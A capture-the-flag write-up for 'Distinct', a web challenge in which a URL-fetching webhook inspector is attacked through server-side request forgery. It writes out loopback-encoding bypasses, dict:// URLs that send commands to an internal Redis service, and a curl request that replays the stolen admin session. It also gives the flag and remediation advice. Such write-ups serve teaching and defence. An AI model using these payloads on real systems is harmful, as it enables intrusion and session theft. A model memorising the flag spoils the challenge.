
# Distinct — Writeup

**Category:** Web / Server-Side Request Forgery  
**Difficulty:** Medium  
**Vulnerability:** SSRF IP-Validation Bypass / Redis Access via dict://  
**Flag:** `WEBVERSE{f83c01f59adae2e070880d2ac7946334}`

## 1. Overview

Distinct is a webhook-inspection application that allows users to submit URLs for server-side fetching.

The application attempts to prevent requests to internal and private network addresses. However, its IP validation does not properly normalize alternative IP representations.

Additionally, the fetcher supports non-HTTP URL schemes, including `dict://`, without applying equivalent security restrictions.

By combining these weaknesses, an attacker can:

1. Bypass the private-IP validation using an alternative representation of localhost.
2. Reach a Redis service running on the internal network.
3. Use the `dict://` protocol to send Redis commands.
4. Retrieve an administrator session token from Redis.
5. Reuse that token to access the administrator panel and retrieve the flag.

**Vulnerability Chain:**

SSRF → IP Validation Bypass → `dict://` → Redis Command Execution → Admin Session Disclosure → Admin Access

## 2. Reconnaissance

### Webhook inspector

The homepage provided a webhook inspector backed by:

```text
POST /fetch.php
```

A normal request looked like:

```json
{
  "url": "https://httpbin.org/anything"
}
```

The application fetched the supplied URL from its server and returned the response.

### Administrator endpoint

The following endpoint was accessible:

```text
/admin.php
```

However, accessing it without administrator privileges was restricted.

The goal was therefore to identify whether the server-side fetcher could reach internal services or expose privileged information.

## 3. SSRF Protection Analysis

### Direct localhost access

A direct request to localhost was blocked:

```json
{
  "url": "http://127.0.0.1/"
}
```

Response:

```text
Internal and private addresses are not allowed.
```

The `file://` scheme was also rejected:

```json
{
  "url": "file:///etc/passwd"
}
```

Response:

```text
The file scheme is not allowed.
```

This suggested that the application had implemented URL-scheme restrictions and private-IP validation.

However, the validation was incomplete.

## 4. IP-Encoding Bypass

### Alternative representations of localhost

Different representations of the IPv4 loopback address were tested.

The following URLs bypassed the application's validation and successfully reached the local web application:

| URL | Result |
|---|---|
| `http://0x7f000001/` | 200 |
| `http://0x7f.0.0.1/` | 200 |
| `http://[::ffff:127.0.0.1]/` | 200 |
| `http://[::ffff:7f00:1]/` | 200 |
| `http://0/` | 200 |

The important observation was that the validator did not canonicalize these alternative representations before checking whether the destination was private.

The underlying cURL request handler still resolved them to the loopback interface.

This created a parser/expression mismatch:

- The application's validator interpreted the supplied hostname.
- cURL resolved the hostname using its own address-parsing behavior.
- The two interpretations did not agree on whether the destination was private.

As a result, requests could reach localhost despite the intended restriction.

## 5. Internal Port Discovery

After confirming localhost access, common internal service ports were probed through the SSRF endpoint.

Most ports returned connection errors.

However, port `6379` returned:

```text
Fetch failed: Empty reply from server
```

This was an important clue.

Port 6379 is the default Redis port. The empty response suggested that the TCP connection was accepted, but the service was not speaking HTTP.

The next step was to test whether the fetcher could communicate with Redis using a different URL scheme.

## 6. Redis Access Through dict://

### Understanding the dict:// scheme

The application's private-IP validation was not consistently applied to the `dict://` scheme.

cURL supports the DICT protocol, which allows requests to be sent to a server using a URL such as:

```text
dict://127.0.0.1:6379/
```

Redis also accepts inline commands over its TCP connection.

This meant that a carefully crafted DICT URL could cause cURL to send Redis-compatible commands to the internal service.

### Step 1 — Enumerate Redis keys

The following request was submitted through the webhook inspector:

```json
{
  "url": "dict://127.0.0.1:6379/KEYS%20*"
}
```

The encoded space `%20` separates the Redis command from its argument.

The response contained:

```text
-ERR unknown subcommand 'libcurl'. Try CLIENT HELP.
*1
$12
adminsession
+OK
```

Despite the initial Redis error, the output revealed a key:

```text
adminsession
```

This indicated that the Redis instance contained an administrator session value.

### Step 2 — Retrieve the administrator session

The following request retrieved the value:

```json
{
  "url": "dict://127.0.0.1:6379/GET%20adminsession"
}
```

The response contained:

```text
$24
adm_6c75161096ca86ff8982
```

The value was the administrator session identifier:

```text
adm_6c75161096ca86ff8982
```

## 7. Administrator Access

The leaked Redis value was reused as the application's `sid` session cookie.

Request:

```bash
curl -b "sid=adm_6c75161096ca86ff8982" \
  https://056f00a0-8469-distinct-00e75.mystery-challenges.webverselabs-pro.com/admin.php
```

The application accepted the session and granted access to the administrator panel.

The admin page revealed the Root signing key:

```text
WEBVERSE{f83c01f59adae2e070880d2ac7946334}
```

## 8. Root Cause

The vulnerability resulted from two weaknesses working together.

### 1. Incomplete IP validation

The application attempted to block private and internal IP addresses but did not normalize alternative IP representations before validation.

This allowed addresses such as:

```text
0x7f000001
```

and IPv4-mapped IPv6 loopback addresses to bypass the filter while still resolving to localhost.

### 2. Inconsistent URL-scheme validation

The application did not apply the same security checks to all supported URL schemes.

In particular, the `dict://` handler could be used to send requests to an internal Redis service.

### 3. Exposed privileged session data

The Redis instance contained an administrator session identifier.

Because the SSRF vulnerability provided access to Redis commands, the attacker could retrieve and reuse that session.

## 9. Remediation

### 1. Restrict URL schemes

If the application only needs to fetch HTTP and HTTPS resources, explicitly allow those schemes and reject everything else.

For example:

```php
$scheme = strtolower(parse_url($url, PHP_URL_SCHEME) ?? '');

if (!in_array($scheme, ['http', 'https'], true)) {
    http_response_code(400);
    exit('Unsupported URL scheme');
}
```

Do not allow schemes such as:

- `dict://`
- `file://`
- `gopher://`
- `ftp://`

unless there is a clearly justified requirement and a dedicated security implementation.

### 2. Canonicalize and validate IP addresses

- Resolve hostnames before connecting.
- Normalize IPv4 and IPv6 representations.
- Reject loopback, private, link-local, multicast, and other prohibited address ranges.
- Validate every resolved address, not only the original hostname.
- Revalidate after DNS resolution to reduce DNS rebinding risks.

### 3. Apply network-level restrictions

Application-level URL validation should not be the only defense.

Use network egress controls to prevent the fetcher from accessing:

- Localhost services.
- Internal application networks.
- Redis and database ports.
- Cloud metadata endpoints.
- Other sensitive infrastructure.

### 4. Protect Redis

- Bind Redis to an appropriate private interface.
- Restrict access using network controls.
- Require authentication and use ACLs.
- Do not store reusable administrator session credentials in an unnecessarily exposed Redis namespace.
- Avoid exposing Redis directly to untrusted application components.

### 5. Protect administrator sessions

- Store session identifiers securely.
- Use unpredictable session tokens.
- Rotate session identifiers after authentication and privilege changes.
- Apply appropriate expiration and revocation.
- Never expose session values through an SSRF-accessible service.

## 10. Key Takeaways

- SSRF filters must validate the actual destination address, not just the hostname's textual representation.
- Different URL parsers can interpret the same address differently.
- URL-scheme restrictions are as important as IP restrictions.
- `dict://` can be dangerous when an HTTP fetcher allows it to reach internal TCP services.
- Redis exposure can lead to session theft and administrator account compromise.
- Defense in depth requires application-level validation and network-level egress restrictions.

## 11. Flag

```text
WEBVERSE{f83c01f59adae2e070880d2ac7946334}
```
